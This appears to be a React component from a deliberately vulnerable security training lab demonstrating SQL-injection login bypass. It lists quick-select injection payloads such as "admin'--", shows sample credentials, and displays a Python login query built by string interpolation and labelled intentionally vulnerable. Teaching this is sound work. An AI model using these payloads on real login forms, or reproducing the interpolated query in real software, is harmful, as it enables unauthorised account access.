import { useState } from "react";
import { API, Card, Input, Btn, Output, PayloadChip, VulnBadge } from "./ui";

const PAYLOADS: { user: string; pass: string; desc: string }[] = [
  { user:"' OR '1'='1'--",        pass:"anything",  desc:"Bypass — login as first user" },
  { user:"admin'--",              pass:"anything",  desc:"Bypass — login as admin" },
  { user:"' OR 1=1 LIMIT 1,1--", pass:"anything",  desc:"Bypass — login as second user" },
  { user:"admin",                 pass:"admin123",  desc:"Valid credentials" },
  { user:"alice",                 pass:"password1", desc:"Valid credentials" },
];

export default function LoginBypass() {
  const [username, setUsername] = useState("admin");
  const [password, setPassword] = useState("admin123");
  const [result,   setResult]   = useState<any>(null);
  const [error,    setError]    = useState("");
  const [loading,  setLoading]  = useState(false);

  async function doLogin() {
    setLoading(true); setError(""); setResult(null);
    try {
      const res  = await fetch(`${API}/login`, { method:"POST", headers:{"Content-Type":"application/json"}, body: JSON.stringify({ username, password }) });
      const data = await res.json();
      setResult(data);
    } catch (e: any) { setError(e.message); }
    finally { setLoading(false); }
  }

  return (
    <div>
      <div style={{ marginBottom:"1.5rem" }}>
        <h2 style={{ color:"#f472b6", margin:0, fontSize:"1.1rem", fontWeight:800 }}>
          Login Bypass <VulnBadge type="auth" />
        </h2>
        <p style={{ color:"#64748b", fontSize:"0.78rem", marginTop:6 }}>
          Login query built via string interpolation — SQL injection in the auth endpoint.
        </p>
      </div>

      <Card title="🔑 Login — /api/login" color="#f472b6" hint="POST">
        <div style={{ marginBottom:"0.75rem" }}>
          <div style={{ fontSize:"0.62rem", color:"#64748b", marginBottom:8 }}>Quick payloads:</div>
          <div style={{ display:"flex", flexWrap:"wrap", gap:8 }}>
            {PAYLOADS.map((p, i) => (
              <button key={i} onClick={() => { setUsername(p.user); setPassword(p.pass); }}
                style={{ background:"rgba(244,114,182,0.08)", color:"#f472b6", border:"1px solid rgba(244,114,182,0.25)", borderRadius:6, padding:"5px 10px", fontSize:"0.67rem", fontFamily:"monospace", cursor:"pointer", textAlign:"left" as const }}>
                <div style={{ fontWeight:700 }}>{p.user}</div>
                <div style={{ color:"#475569", fontSize:"0.6rem" }}>{p.desc}</div>
              </button>
            ))}
          </div>
        </div>

        <Input label="Username" value={username} onChange={setUsername} mono />
        <Input label="Password" value={password} onChange={setPassword} mono />

        <div style={{ fontSize:"0.65rem", color:"#475569", fontFamily:"monospace", marginBottom:10 }}>
          SQL: <span style={{ color:"#fbbf24" }}>SELECT ... FROM users WHERE username='<span style={{color:"#f87171"}}>{username}</span>' AND password='<span style={{color:"#f87171"}}>{password}</span>'</span>
        </div>
        <Btn onClick={doLogin} color="#be185d" disabled={loading}>{loading ? "Logging in…" : "Login"}</Btn>
        <Output data={result} error={error} />
      </Card>

      <Card title="📖 How it works" color="#475569">
        <pre style={{ background:"rgba(0,0,0,0.4)", border:"1px solid rgba(244,114,182,0.2)", borderRadius:6, padding:"10px 14px", color:"#f472b6", fontSize:"0.72rem", margin:0 }}>
{`# INTENTIONALLY VULNERABLE
query = f"""SELECT id, username, role, secret FROM users
           WHERE username='{username}' AND password='{password}'"""
c.execute(query)
# payload: username = admin'--
# result:  WHERE username='admin'--' AND password='anything'
#          password check is commented out → bypassed`}
        </pre>
      </Card>
    </div>
  );
}
